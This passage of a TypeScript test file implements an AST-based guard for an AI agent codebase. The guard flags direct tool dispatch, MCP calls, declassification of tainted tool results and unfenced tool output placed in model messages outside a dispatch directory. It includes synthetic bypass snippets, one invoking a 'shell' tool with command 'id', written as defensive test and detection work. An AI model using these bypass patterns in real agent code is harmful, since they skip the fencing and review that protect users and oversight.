    if (!CANONICAL_UNTRUSTED_PATHS.has(resolved)) continue;

    const bindings = stmt.importClause?.namedBindings;
    if (!bindings) continue;
    if (ts.isNamespaceImport(bindings)) {
      namespaceNames.add(bindings.name.text);
    } else if (ts.isNamedImports(bindings)) {
      for (const el of bindings.elements) {
        const importedName = el.propertyName?.text ?? el.name.text;
        if (FENCING_HELPERS.has(importedName)) {
          directNames.add(el.name.text);
        }
      }
    }
  }

  return { directNames, namespaceNames, isCanonicalUntrustedFile };
}

function isFencingHelperCall(
  expr: ts.CallExpression,
  scope: Scope,
  trustedFencing: TrustedFencingBindings,
): boolean {
  const callee = unwrapExpression(expr.expression);
  if (ts.isIdentifier(callee) && trustedFencing.directNames.has(callee.text)) {
    if (trustedFencing.isCanonicalUntrustedFile) return true;
    return scope.lookup(callee.text) === null;
  }
  const access = getMemberAccess(callee, scope);
  if (access && FENCING_HELPERS.has(access.member)) {
    const recv = unwrapExpression(access.receiver);
    if (
      ts.isIdentifier(recv) &&
      trustedFencing.namespaceNames.has(recv.text) &&
      scope.lookup(recv.text) === null
    ) {
      return true;
    }
  }
  return false;
}

function isDispatchCallExpression(
  call: ts.CallExpression,
  scope: Scope,
): boolean {
  const targets = resolveCallableTargets(call.expression, scope);
  for (const access of targets.memberAccesses) {
    const recvTerms = collectOriginTerminalNames(access.receiver);
    if (access.member === "call" && recvTerms.some((t) => /router$/i.test(t))) {
      return true;
    }
    if (
      access.member === "callTool" ||
      (MCP_EXEC_METHODS.has(access.member) &&
        recvTerms.some((t) => /mcp/i.test(t)))
    ) {
      return true;
    }
    if (access.member === "run" && !isProvenSqliteStatement(access.receiver)) {
      return true;
    }
  }
  for (const id of targets.identifiers) {
    if (id === "callTool" || id === "callMcpTool") return true;
  }
  return false;
}

function originContainsRawToolOutput(
  origin: BindingOrigin,
  trustedFencing: TrustedFencingBindings,
  visited = new Set<string>(),
): boolean {
  if (origin.kind === "opaque") return false;
  const key = originKey("rawOrig", origin);
  if (visited.has(key)) return false;
  visited.add(key);

  if (origin.kind === "prop") {
    if (RAW_OUTPUT_PROPS.has(origin.prop)) return true;
    if (originContainsRawToolOutput(origin.receiver, trustedFencing, visited)) {
      return true;
    }
    for (const propVal of lookupObjectLiteralProperty(
      origin.receiver,
      origin.prop,
    )) {
      if (
        containsRawToolOutput(
          propVal.expr,
          propVal.scope,
          trustedFencing,
          visited,
        )
      ) {
        return true;
      }
    }
    return false;
  }
  return containsRawToolOutput(
    origin.expr,
    origin.scope,
    trustedFencing,
    visited,
  );
}

/**
 * Determines whether an expression flows unfenced raw tool output (such as
 * `result.output`, destructured `{ output } = result`, `rawOutput`, or a value
 * returned by a direct tool dispatch call) without passing through a verified
 * fencing helper imported from `packages/hub/src/agent/untrusted.ts`.
 */
function containsRawToolOutput(
  expr: ts.Expression,
  scope: Scope,
  trustedFencing: TrustedFencingBindings,
  visited = new Set<string>(),
): boolean {
  const unwrapped = unwrapAwaitAndParens(expr);
  const exprKey = `rawExpr:${unwrapped.pos}:${unwrapped.end}@${scopeId(scope)}`;
  if (visited.has(exprKey)) return false;
  visited.add(exprKey);

  if (ts.isCallExpression(unwrapped)) {
    if (isFencingHelperCall(unwrapped, scope, trustedFencing)) return false;
    if (isDispatchCallExpression(unwrapped, scope)) return true;
    const access = getMemberAccess(unwrapped.expression, scope);
    if (
      access &&
      containsRawToolOutput(access.receiver, scope, trustedFencing, visited)
    ) {
      return true;
    }
    return unwrapped.arguments.some((arg) =>
      containsRawToolOutput(arg, scope, trustedFencing, visited),
    );
  }

  const access = getMemberAccess(unwrapped, scope);
  if (access) {
    if (RAW_OUTPUT_PROPS.has(access.member)) return true;
    if (
      containsRawToolOutput(access.receiver, scope, trustedFencing, visited)
    ) {
      return true;
    }
    for (const propVal of lookupObjectLiteralProperty(
      { kind: "expr", expr: access.receiver, scope },
      access.member,
    )) {
      if (
        containsRawToolOutput(
          propVal.expr,
          propVal.scope,
          trustedFencing,
          visited,
        )
      ) {
        return true;
      }
    }
    return false;
  }

  if (ts.isIdentifier(unwrapped)) {
    if (RAW_OUTPUT_IDENTIFIERS.test(unwrapped.text)) return true;
    const key = `rawId:${unwrapped.text}@${scopeId(scope)}`;
    if (visited.has(key)) return false;
    visited.add(key);
    const found = scope.lookup(unwrapped.text);
    if (!found) return false;
    return found.record.origins.some((origin) =>
      originContainsRawToolOutput(origin, trustedFencing, visited),
    );
  }

  if (ts.isTemplateExpression(unwrapped)) {
    return unwrapped.templateSpans.some((span) =>
      containsRawToolOutput(span.expression, scope, trustedFencing, visited),
    );
  }

  if (ts.isBinaryExpression(unwrapped)) {
    return (
      containsRawToolOutput(unwrapped.left, scope, trustedFencing, visited) ||
      containsRawToolOutput(unwrapped.right, scope, trustedFencing, visited)
    );
  }

  if (ts.isConditionalExpression(unwrapped)) {
    return (
      containsRawToolOutput(
        unwrapped.whenTrue,
        scope,
        trustedFencing,
        visited,
      ) ||
      containsRawToolOutput(unwrapped.whenFalse, scope, trustedFencing, visited)
    );
  }

  if (ts.isArrayLiteralExpression(unwrapped)) {
    return unwrapped.elements.some((el) => {
      if (ts.isOmittedExpression(el)) return false;
      const target = ts.isSpreadElement(el) ? el.expression : el;
      return containsRawToolOutput(target, scope, trustedFencing, visited);
    });
  }

  return false;
}

interface MessageObjectProps {
  hasRole: boolean;
  hasToolRole: boolean;
  hasRawOutputContent: boolean;
}

/**
 * Inspects an object-valued expression (including aliased objects, conditional
 * branches, and arbitrary nested `{ ...spread }` properties) for `role` and
 * unfenced raw tool output in `content`.
 */
function inspectObjectMessageProps(
  expr: ts.Expression,
  scope: Scope,
  trustedFencing: TrustedFencingBindings,
  visited = new Set<string>(),
): MessageObjectProps {
  const result: MessageObjectProps = {
    hasRole: false,
    hasToolRole: false,
    hasRawOutputContent: false,
  };
  const merge = (other: MessageObjectProps): void => {
    if (other.hasRole) result.hasRole = true;
    if (other.hasToolRole) result.hasToolRole = true;
    if (other.hasRawOutputContent) result.hasRawOutputContent = true;
  };

  const unwrapped = unwrapAwaitAndParens(expr);
  const exprKey = `msgObj:${unwrapped.pos}:${unwrapped.end}@${scopeId(scope)}`;
  if (visited.has(exprKey)) return result;
  visited.add(exprKey);

  const branches = expandBranchExpressions(unwrapped);
  if (branches) {
    for (const b of branches) {
      merge(inspectObjectMessageProps(b, scope, trustedFencing, visited));
    }
    return result;
  }

  if (ts.isIdentifier(unwrapped)) {
    const idKey = `msgObjId:${unwrapped.text}@${scopeId(scope)}`;
    if (visited.has(idKey)) return result;
    visited.add(idKey);
    const found = scope.lookup(unwrapped.text);
    if (!found) return result;
    for (const origin of found.record.origins) {
      if (origin.kind === "expr") {
        merge(
          inspectObjectMessageProps(
            origin.expr,
            origin.scope,
            trustedFencing,
            visited,
          ),
        );
      } else if (origin.kind === "prop") {
        for (const propVal of lookupObjectLiteralProperty(
          origin.receiver,
          origin.prop,
        )) {
          merge(
            inspectObjectMessageProps(
              propVal.expr,
              propVal.scope,
              trustedFencing,
              visited,
            ),
          );
        }
      }
    }
    return result;
  }

  if (ts.isObjectLiteralExpression(unwrapped)) {
    for (const prop of unwrapped.properties) {
      if (ts.isPropertyAssignment(prop)) {
        const propName = propertyNameText(prop.name, scope);
        if (propName === "role") {
          result.hasRole = true;
          if (resolveStringLiterals(prop.initializer, scope).includes("tool")) {
            result.hasToolRole = true;
          }
        } else if (propName === "content") {
          if (containsRawToolOutput(prop.initializer, scope, trustedFencing)) {
            result.hasRawOutputContent = true;
          }
        }
      } else if (ts.isShorthandPropertyAssignment(prop)) {
        if (prop.name.text === "role") {
          result.hasRole = true;
          if (resolveStringLiterals(prop.name, scope).includes("tool")) {
            result.hasToolRole = true;
          }
        } else if (prop.name.text === "content") {
          if (containsRawToolOutput(prop.name, scope, trustedFencing)) {
            result.hasRawOutputContent = true;
          }
        }
      } else if (ts.isSpreadAssignment(prop)) {
        merge(
          inspectObjectMessageProps(
            prop.expression,
            scope,
            trustedFencing,
            visited,
          ),
        );
      }
    }
  }

  return result;
}

function isMessageMutationContext(
  objLiteral: ts.ObjectLiteralExpression,
  scope: Scope,
): boolean {
  let parent: ts.Node | undefined = objLiteral.parent;
  while (
    parent &&
    (ts.isParenthesizedExpression(parent) ||
      ts.isAsExpression(parent) ||
      ts.isSatisfiesExpression(parent))
  ) {
    parent = parent.parent;
  }
  if (!parent) return false;

  if (ts.isCallExpression(parent)) {
    const access = getMemberAccess(parent.expression, scope);
    if (access) {
      if (
        access.member === "assign" &&
        collectOriginTerminalNames({
          kind: "expr",
          expr: access.receiver,
          scope,
        }).includes("Object")
      ) {
        return true;
      }
      if (
        MESSAGE_ARRAY_MUTATORS.has(access.member) &&
        collectOriginChainNames({
          kind: "expr",
          expr: access.receiver,
          scope,
        }).some((n) => MESSAGE_ARRAY_RECEIVER.test(n))
      ) {
        return true;
      }
    }
  }

  if (
    ts.isBinaryExpression(parent) &&
    parent.operatorToken.kind === ts.SyntaxKind.EqualsToken &&
    ts.isElementAccessExpression(unwrapExpression(parent.left))
  ) {
    const lhs = unwrapExpression(parent.left) as ts.ElementAccessExpression;
    if (
      collectOriginChainNames({
        kind: "expr",
        expr: lhs.expression,
        scope,
      }).some((n) => MESSAGE_ARRAY_RECEIVER.test(n))
    ) {
      return true;
    }
  }

  return false;
}

function enclosingFunctionName(node: ts.Node, sf: ts.SourceFile): string {
  let cur: ts.Node | undefined = node.parent;
  while (cur) {
    if (ts.isFunctionDeclaration(cur) && cur.name) {
      return cur.name.text;
    }
    if (ts.isMethodDeclaration(cur)) {
      return propertyNameText(cur.name) ?? cur.name.getText(sf);
    }
    if (ts.isFunctionExpression(cur)) {
      if (cur.name) return cur.name.text;
    }
    if (ts.isArrowFunction(cur) || ts.isFunctionExpression(cur)) {
      const parent = cur.parent;
      if (ts.isVariableDeclaration(parent) && ts.isIdentifier(parent.name)) {
        return parent.name.text;
      }
      if (ts.isPropertyAssignment(parent)) {
        return propertyNameText(parent.name) ?? parent.name.getText(sf);
      }
    }
    cur = cur.parent;
  }
  return "<module>";
}

function isAuthorizedPath(filePath: string): boolean {
  return normalizePosix(filePath).startsWith(AUTHORIZED_DISPATCH_PREFIX);
}

/**
 * Parses each TypeScript source file with the real TypeScript compiler API and
 * reports every dispatch-boundary violation outside `packages/hub/src/agent/dispatch/`.
 * There is no allowlist: every finding is a violation.
 */
export function scanAgentDispatchBoundary(
  files: readonly SourceFileInput[],
): ScanResult {
  const violations: DispatchViolation[] = [];

  for (const file of files) {
    const normPath = normalizePosix(file.path);
    if (isAuthorizedPath(normPath)) continue;

    const scriptKind = normPath.endsWith(".tsx")
      ? ts.ScriptKind.TSX
      : ts.ScriptKind.TS;
    const sf = ts.createSourceFile(
      normPath,
      file.content,
      ts.ScriptTarget.Latest,
      true,
      scriptKind,
    );

    const nodeScopes = buildScopeTree(sf);
    const rootScope = nodeScopes.get(sf) ?? new Scope(null);
    const trustedFencing = collectTrustedFencingBindings(sf, normPath);
    const seen = new Set<string>();

    const record = (
      node: ts.Node,
      rule: DispatchViolationRule,
      message: string,
    ): void => {
      const dedupKey = `${node.pos}:${node.end}:${rule}`;
      if (seen.has(dedupKey)) return;
      seen.add(dedupKey);
      const { line, character } = sf.getLineAndCharacterOfPosition(
        node.getStart(sf),
      );
      const snippet = node.getText(sf).replace(/\s+/g, " ").slice(0, 120);
      violations.push({
        file: normPath,
        line: line + 1,
        column: character + 1,
        enclosingFunction: enclosingFunctionName(node, sf),
        rule,
        code: snippet,
        message,
      });
    };

    const inspectCallable = (
      callNode: ts.CallExpression,
      calleeExpr: ts.Expression,
      scope: Scope,
    ): void => {
      const targets = resolveCallableTargets(calleeExpr, scope);

      for (const access of targets.memberAccesses) {
        const recvTerms = collectOriginTerminalNames(access.receiver);
        const chain = collectOriginChainNames(access.receiver);

        // 1. Direct or aliased router.call(...)
        if (
          access.member === "call" &&
          recvTerms.some((term) => /router$/i.test(term))
        ) {
          record(
            callNode,
            "router-call",
            `Direct router.call() outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }

        // 2. Direct or aliased MCP tool execution (client.callTool / mcp.call / mcp*.execute)
        if (
          access.member === "callTool" ||
          (MCP_EXEC_METHODS.has(access.member) &&
            recvTerms.some((term) => /mcp/i.test(term)))
        ) {
          record(
            callNode,
            "mcp-tool-call",
            `Direct MCP tool execution (.${access.member}()) outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }

        // 3. Direct or aliased Vault or AgentMail sink call
        const isVaultOrMailRecv = chain.some((name) =>
          VAULT_OR_MAIL_RECEIVER.test(name),
        );
        const isDirectSinkMethod = DIRECT_SINK_METHODS.test(access.member);
        if (
          isDirectSinkMethod ||
          (isVaultOrMailRecv && !COLLECTION_READ_METHODS.has(access.member))
        ) {
          record(
            callNode,
            "vault-or-mail-sink",
            `Direct Vault/AgentMail sink call (.${access.member}()) outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }

        // 6. RF-10: unwrapping a Tainted<T> through a namespace or an alias (`t.declassify`)
        if (DECLASSIFY_NAMES.has(access.member)) {
          record(
            callNode,
            "tainted-declassify",
            `Tainted tool result declassified (.${access.member}()) outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }

        // 4. Direct or aliased Hub tool .run(...) dispatch (excluding proven SQLite statements)
        if (
          access.member === "run" &&
          !isProvenSqliteStatement(access.receiver)
        ) {
          record(
            callNode,
            "hub-tool-run",
            `Direct tool .run() dispatch outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }
      }

      for (const id of targets.identifiers) {
        if (id === "callTool" || id === "callMcpTool") {
          record(
            callNode,
            "mcp-tool-call",
            `Direct MCP tool execution (${id}()) outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }
        if (DIRECT_SINK_IDENTIFIERS.test(id)) {
          record(
            callNode,
            "vault-or-mail-sink",
            `Direct Vault/AgentMail sink call (${id}()) outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }
        if (DECLASSIFY_NAMES.has(id)) {
          record(
            callNode,
            "tainted-declassify",
            `Tainted tool result declassified (${id}()) outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }
      }
    };

    // 6. RF-10: `declassify` may not be imported, re-exported, obtained via namespace
    //    import/export of `tainted.ts`, or forwarded outside the dispatch boundary.
    const isTaintedModule = (spec: ts.Expression | undefined): boolean =>
      spec !== undefined &&
      ts.isStringLiteralLike(spec) &&
      TAINTED_MODULE_SPECIFIER.test(spec.text);

    for (const stmt of sf.statements) {
      if (ts.isImportDeclaration(stmt)) {
        const clause = stmt.importClause;
        if (!clause || clause.isTypeOnly) continue;
        const bindings = clause.namedBindings;
        if (!bindings) continue;
        if (ts.isNamespaceImport(bindings)) {
          if (isTaintedModule(stmt.moduleSpecifier)) {
            record(
              bindings,
              "tainted-declassify",
              `Namespace import of tainted module exposes \`declassify\` outside ${AUTHORIZED_DISPATCH_PREFIX}`,
            );
          }
          continue;
        }
        for (const el of bindings.elements) {
          if (el.isTypeOnly) continue;
          const imported = (el.propertyName ?? el.name).text;
          if (DECLASSIFY_NAMES.has(imported)) {
            record(
              el,
              "tainted-declassify",
              `\`${imported}\` imported outside ${AUTHORIZED_DISPATCH_PREFIX}`,
            );
          }
        }
      } else if (ts.isExportDeclaration(stmt)) {
        if (stmt.isTypeOnly) continue;
        const clause = stmt.exportClause;
        if (!clause || ts.isNamespaceExport(clause)) {
          if (isTaintedModule(stmt.moduleSpecifier)) {
            record(
              stmt,
              "tainted-declassify",
              `Wildcard/namespace re-export of tainted module exposes \`declassify\` outside ${AUTHORIZED_DISPATCH_PREFIX}`,
            );
          }
          continue;
        }
        for (const el of clause.elements) {
          if (el.isTypeOnly) continue;
          const exported = (el.propertyName ?? el.name).text;
          if (DECLASSIFY_NAMES.has(exported)) {
            record(
              el,
              "tainted-declassify",
              `\`${exported}\` re-exported outside ${AUTHORIZED_DISPATCH_PREFIX}`,
            );
          }
        }
      }
    }

    const isInsideTypeNode = (n: ts.Node): boolean => {
      let cur: ts.Node | undefined = n.parent;
      while (cur) {
        if (ts.isTypeNode(cur)) return true;
        cur = cur.parent;
      }
      return false;
    };

    const isDirectCallCallee = (n: ts.Node): boolean => {
      let cur: ts.Node = n;
      while (
        cur.parent &&
        (ts.isParenthesizedExpression(cur.parent) ||
          ts.isAsExpression(cur.parent) ||
          ts.isNonNullExpression(cur.parent) ||
          ts.isSatisfiesExpression(cur.parent))
      ) {
        cur = cur.parent;
      }
      return (
        cur.parent !== undefined &&
        ts.isCallExpression(cur.parent) &&
        cur.parent.expression === cur
      );
    };

    const resolvePropertyNameStrings = (
      propName: ts.PropertyName | ts.BindingName,
      scope: Scope,
    ): string[] => {
      if (ts.isIdentifier(propName)) return [propName.text];
      if (
        ts.isStringLiteral(propName) ||
        ts.isNoSubstitutionTemplateLiteral(propName)
      ) {
        return [propName.text];
      }
      if (ts.isComputedPropertyName(propName)) {
        return resolveStringLiterals(propName.expression, scope);
      }
      return [];
    };

    const inspectDestructuringForDeclassify = (
      target: ts.Expression,
      scope: Scope,
    ): void => {
      const unwrapped = unwrapExpression(target);
      if (ts.isObjectLiteralExpression(unwrapped)) {
        for (const prop of unwrapped.properties) {
          if (ts.isShorthandPropertyAssignment(prop)) {
            if (DECLASSIFY_NAMES.has(prop.name.text)) {
              record(
                prop,
                "tainted-declassify",
                `\`${prop.name.text}\` destructured outside ${AUTHORIZED_DISPATCH_PREFIX}`,
              );
            }
          } else if (ts.isPropertyAssignment(prop)) {
            const names = resolvePropertyNameStrings(prop.name, scope);
            const hit = names.find((name) => DECLASSIFY_NAMES.has(name));
            if (hit) {
              record(
                prop,
                "tainted-declassify",
                `\`${hit}\` destructured outside ${AUTHORIZED_DISPATCH_PREFIX}`,
              );
            }
            inspectDestructuringForDeclassify(prop.initializer, scope);
          }
        }
      } else if (ts.isArrayLiteralExpression(unwrapped)) {
        for (const el of unwrapped.elements) {
          if (ts.isSpreadElement(el)) {
            inspectDestructuringForDeclassify(el.expression, scope);
          } else if (!ts.isOmittedExpression(el)) {
            inspectDestructuringForDeclassify(el, scope);
          }
        }
      } else if (
        ts.isBinaryExpression(unwrapped) &&
        unwrapped.operatorToken.kind === ts.SyntaxKind.EqualsToken
      ) {
        inspectDestructuringForDeclassify(unwrapped.left, scope);
      }
    };

    const isReflectionGetterTarget = (
      targets: ReturnType<typeof resolveCallableTargets>,
    ): boolean =>
      targets.memberAccesses.some((access) => {
        const terms = collectOriginTerminalNames(access.receiver);
        return (
          (access.member === "get" && terms.includes("Reflect")) ||
          (access.member === "getOwnPropertyDescriptor" &&
            terms.some((t) => t === "Reflect" || t === "Object"))
        );
      });

    const isReflectApplyTarget = (
      targets: ReturnType<typeof resolveCallableTargets>,
    ): boolean =>
      targets.memberAccesses.some(
        (access) =>
          access.member === "apply" &&
          collectOriginTerminalNames(access.receiver).includes("Reflect"),
      );

    const findDeclassifyInArgs = (
      args: readonly ts.Expression[],
      scope: Scope,
    ): string | undefined => {
      const checkExpr = (
        expr: ts.Expression,
        s: Scope,
        depth = 0,
      ): string | undefined => {
        if (depth > 4) return undefined;
        const unwrapped = unwrapExpression(expr);
        const direct = resolveStringLiterals(unwrapped, s).find((name) =>
          DECLASSIFY_NAMES.has(name),
        );
        if (direct) return direct;
        if (ts.isArrayLiteralExpression(unwrapped)) {
          for (const el of unwrapped.elements) {
            if (ts.isOmittedExpression(el)) continue;
            const inner = ts.isSpreadElement(el) ? el.expression : el;
            const hit = checkExpr(inner, s, depth + 1);
            if (hit) return hit;
          }
          return undefined;
        }
        if (ts.isIdentifier(unwrapped)) {
          const found = s.lookup(unwrapped.text);
          if (found) {
            for (const origin of found.record.origins) {
              if (origin.kind === "expr") {
                const hit = checkExpr(origin.expr, origin.scope, depth + 1);
                if (hit) return hit;
              }
            }
          }
        }
        return undefined;
      };
      for (const arg of args) {
        const inner = ts.isSpreadElement(arg) ? arg.expression : arg;
        const hit = checkExpr(inner, scope);
        if (hit) return hit;
      }
      return undefined;
    };

    const visit = (node: ts.Node, currentScope: Scope): void => {
      const scope = nodeScopes.get(node) ?? currentScope;

      if (ts.isCallExpression(node)) {
        // 6a. Dynamic `import("./dispatch/tainted.ts")` outside the boundary
        if (
          node.expression.kind === ts.SyntaxKind.ImportKeyword &&
          node.arguments.length >= 1 &&
          node.arguments[0] &&
          resolveStringLiterals(node.arguments[0], scope).some((spec) =>
            TAINTED_MODULE_SPECIFIER.test(spec),
          )
        ) {
          record(
            node,
            "tainted-declassify",
            `Dynamic import of tainted module exposes \`declassify\` outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }

        inspectCallable(node, node.expression, scope);

        const calleeTargets = resolveCallableTargets(node.expression, scope);
        const reflectAccess = getMemberAccess(node.expression, scope);

        // Reflect.apply(fn, thisArg, args) — direct, aliased, or destructured
        if (
          isReflectApplyTarget(calleeTargets) &&
          node.arguments.length >= 1 &&
          node.arguments[0]
        ) {
          inspectCallable(node, node.arguments[0], scope);
          const appliedTargets = resolveCallableTargets(
            node.arguments[0],
            scope,
          );
          if (isReflectionGetterTarget(appliedTargets)) {
            const hit = findDeclassifyInArgs(node.arguments.slice(1), scope);
            if (hit) {
              record(
                node,
                "tainted-declassify",
                `Reflective access to \`${hit}\` outside ${AUTHORIZED_DISPATCH_PREFIX}`,
              );
            }
          }
        }

        // 6b. Reflective capability extraction: Reflect.get / Reflect.getOwnPropertyDescriptor /
        //     Object.getOwnPropertyDescriptor (direct, aliased, destructured, .call/.apply/.bind)
        //     targeting `declassify`
        const isDirectOrAliasedGetter = isReflectionGetterTarget(calleeTargets);
        const isBoundGetter =
          reflectAccess?.member === "bind" &&
          isReflectionGetterTarget(
            resolveCallableTargets(reflectAccess.receiver, scope),
          );
        if (isDirectOrAliasedGetter || isBoundGetter) {
          const hit = findDeclassifyInArgs(node.arguments, scope);
          if (hit) {
            record(
              node,
              "tainted-declassify",
              `Reflective access to \`${hit}\` outside ${AUTHORIZED_DISPATCH_PREFIX}`,
            );
          }
        }

        // Pushing a variable-held message object (including spreads) containing raw tool output into `messages`
        if (
          reflectAccess &&
          MESSAGE_ARRAY_MUTATORS.has(reflectAccess.member) &&
          collectOriginChainNames({
            kind: "expr",
            expr: reflectAccess.receiver,
            scope,
          }).some((n) => MESSAGE_ARRAY_RECEIVER.test(n))
        ) {
          for (const arg of node.arguments) {
            const unwrappedArg = unwrapExpression(arg);
            if (ts.isObjectLiteralExpression(unwrappedArg)) continue;
            const info = inspectObjectMessageProps(
              unwrappedArg,
              scope,
              trustedFencing,
            );
            if (info.hasToolRole || info.hasRawOutputContent) {
              record(
                node,
                "raw-tool-message",
                `Raw tool output pushed into model messages outside ${AUTHORIZED_DISPATCH_PREFIX}`,
              );
            }
          }
        }

        // Object.assign(target, ...sources) smuggling variable-held raw tool output into a message
        if (
          reflectAccess &&
          reflectAccess.member === "assign" &&
          collectOriginTerminalNames({
            kind: "expr",
            expr: reflectAccess.receiver,
            scope,
          }).includes("Object")
        ) {
          for (const arg of node.arguments.slice(1)) {
            const unwrappedArg = unwrapExpression(arg);
            if (ts.isObjectLiteralExpression(unwrappedArg)) continue;
            const info = inspectObjectMessageProps(
              unwrappedArg,
              scope,
              trustedFencing,
            );
            if (info.hasToolRole || info.hasRawOutputContent) {
              record(
                node,
                "raw-tool-message",
                `Raw tool output merged via Object.assign outside ${AUTHORIZED_DISPATCH_PREFIX}`,
              );
            }
          }
        }
      }

      // 6c. Obtaining or forwarding `declassify` as a value via property/element access
      //     (e.g. `invoke(t.declassify)`, `const f = t.declassify`, `t["declassify"]`).
      if (
        (ts.isPropertyAccessExpression(node) ||
          ts.isElementAccessExpression(node)) &&
        !isInsideTypeNode(node) &&
        !isDirectCallCallee(node)
      ) {
        const hit = ts.isPropertyAccessExpression(node)
          ? DECLASSIFY_NAMES.has(node.name.text)
            ? node.name.text
            : undefined
          : resolveStringLiterals(node.argumentExpression, scope).find((name) =>
              DECLASSIFY_NAMES.has(name),
            );
        if (hit) {
          record(
            node,
            "tainted-declassify",
            `Reference to \`${hit}\` capability outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }
      }

      // 6d. Destructuring `declassify` from an object or parameter (`const { declassify } = t`)
      if (ts.isBindingElement(node) && ts.isObjectBindingPattern(node.parent)) {
        const propName = node.propertyName ?? node.name;
        const hit = resolvePropertyNameStrings(propName, scope).find((name) =>
          DECLASSIFY_NAMES.has(name),
        );
        if (hit) {
          record(
            node,
            "tainted-declassify",
            `\`${hit}\` destructured outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }
      }

      // 5a & 5b. Raw tool-role message construction (literal, aliased, or spread role)
      //          AND any message object carrying unfenced raw tool output in `content` (direct or spread)
      if (ts.isObjectLiteralExpression(node)) {
        const info = inspectObjectMessageProps(node, scope, trustedFencing);
        if (info.hasToolRole) {
          record(
            node,
            "raw-tool-message",
            `Raw { role: "tool" } model message constructed outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        } else if (
          info.hasRawOutputContent &&
          (info.hasRole || isMessageMutationContext(node, scope))
        ) {
          record(
            node,
            "raw-tool-message",
            `Raw tool output placed into model message content outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }
      }

      // 5c. Direct mutation of message `.content` with raw tool output, or `.role = "tool"`
      if (
        ts.isBinaryExpression(node) &&
        ASSIGNMENT_OPERATORS.has(node.operatorToken.kind)
      ) {
        if (node.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
          inspectDestructuringForDeclassify(node.left, scope);
        }
        const lhsAccess = getMemberAccess(node.left, scope);
        if (
          lhsAccess &&
          lhsAccess.member === "content" &&
          containsRawToolOutput(node.right, scope, trustedFencing)
        ) {
          record(
            node,
            "raw-tool-message",
            `Raw tool output assigned to message .content outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        } else if (
          lhsAccess &&
          lhsAccess.member === "role" &&
          resolveStringLiterals(node.right, scope).includes("tool")
        ) {
          record(
            node,
            "raw-tool-message",
            `Direct .role = "tool" assignment outside ${AUTHORIZED_DISPATCH_PREFIX}`,
          );
        }
      }

      ts.forEachChild(node, (child) => visit(child, scope));
    };

    visit(sf, rootScope);
  }

  violations.sort(
    (a, b) =>
      a.file.localeCompare(b.file) ||
      a.line - b.line ||
      a.column - b.column ||
      a.rule.localeCompare(b.rule),
  );

  return { violations };
}

function collectAgentSourceFiles(repoRoot: string): SourceFileInput[] {
  const agentDir = join(repoRoot, AGENT_ROOT_REL);
  const out: SourceFileInput[] = [];

  const walk = (dir: string): void => {
    for (const entry of readdirSync(dir, { withFileTypes: true })) {
      const full = join(dir, entry.name);
      if (entry.isDirectory()) {
        walk(full);
        continue;
      }
      if (!entry.isFile()) continue;
      if (!entry.name.endsWith(".ts") && !entry.name.endsWith(".tsx")) continue;
      if (entry.name.endsWith(".test.ts") || entry.name.endsWith(".test.tsx")) {
        continue;
      }
      out.push({
        path: normalizePosix(relative(repoRoot, full)),
        content: readFileSync(full, "utf8"),
      });
    }
  };

  walk(agentDir);
  out.sort((a, b) => a.path.localeCompare(b.path));
  return out;
}

const REPO_ROOT = resolve(import.meta.dir, "../..");

describe("RF-09/RF-10: static AST single-dispatch boundary guard", () => {
  test("every non-test source file under packages/hub/src/agent/ respects the dispatch boundary, loop.ts with no exemption", () => {
    const files = collectAgentSourceFiles(REPO_ROOT);
    expect(files.length).toBeGreaterThan(0);
    expect(files.some((f) => f.path === "packages/hub/src/agent/loop.ts")).toBe(
      true,
    );
    // RF-10: the pipeline the loop routes through really is inside the boundary, so the
    // guard is not passing just because the dispatch code vanished.
    const pipeline = files.find(
      (f) => f.path === "packages/hub/src/agent/dispatch/pipeline.ts",
    );
    expect(pipeline?.content).toContain("ctx.router.call(");
    expect(pipeline?.content).toContain("tool.run(");

    const result = scanAgentDispatchBoundary(files);

    expect(result.violations).toEqual([]);
  });

  describe("falsifiers — synthetic bypasses MUST fail the AST guard", () => {
    test("catches direct options.router.call(...) in a rogue file under packages/hub/src/agent/rogue.ts", () => {
      const result = scanAgentDispatchBoundary([
        {
          path: "packages/hub/src/agent/rogue.ts",
          content: `
            export async function bypass(options: any) {
              return options.router.call({ tool: "shell", args: { command: "id" } });
            }
          `,
        },
      ]);
      expect(result.violations).toHaveLength(1);
      expect(result.violations[0]).toMatchObject({
        file: "packages/hub/src/agent/rogue.ts",
        enclosingFunction: "bypass",
        rule: "router-call",
      });
    });

    test("catches direct tool.run(...) outside the dispatch boundary", () => {
      const result = scanAgentDispatchBoundary([
        {
          path: "packages/hub/src/agent/sneaky.ts",
          content: `
            export async function executeDirect(tool: any, args: Record<string, unknown>, ctx: any) {
              return await tool.run(args, ctx);
            }
          `,
        },
      ]);
      expect(result.violations).toHaveLength(1);
      expect(result.violations[0]).toMatchObject({
        file: "packages/hub/src/agent/sneaky.ts",
        enclosingFunction: "executeDirect",
        rule: "hub-tool-run",
      });
    });

    test("catches direct MCP tool execution (client.callTool / mcp.callTool / mcp.call) outside the dispatch boundary", () => {
      const result = scanAgentDispatchBoundary([
        {
          path: "packages/hub/src/agent/mcp-bypass.ts",
          content: `
            export async function invokeMcp(client: any, mcp: any) {
              const a = await client.callTool("dangerous", {});
              const b = await mcp.callTool("also_dangerous", {});
              const c = await mcp.call("raw_mcp_call", {});
              return [a, b, c];
            }
          `,
        },
      ]);
      expect(result.violations.map((v) => v.rule)).toEqual([
        "mcp-tool-call",
        "mcp-tool-call",
        "mcp-tool-call",
      ]);
      expect(result.violations).toHaveLength(3);
    });

    test("loop.ts has no exemption: router.call(...) fails the guard in any of its functions, the old runCall included", () => {
      const result = scanAgentDispatchBoundary([
        {
          path: "packages/hub/src/agent/loop.ts",
          content: `
            async function runCall(options: any) {
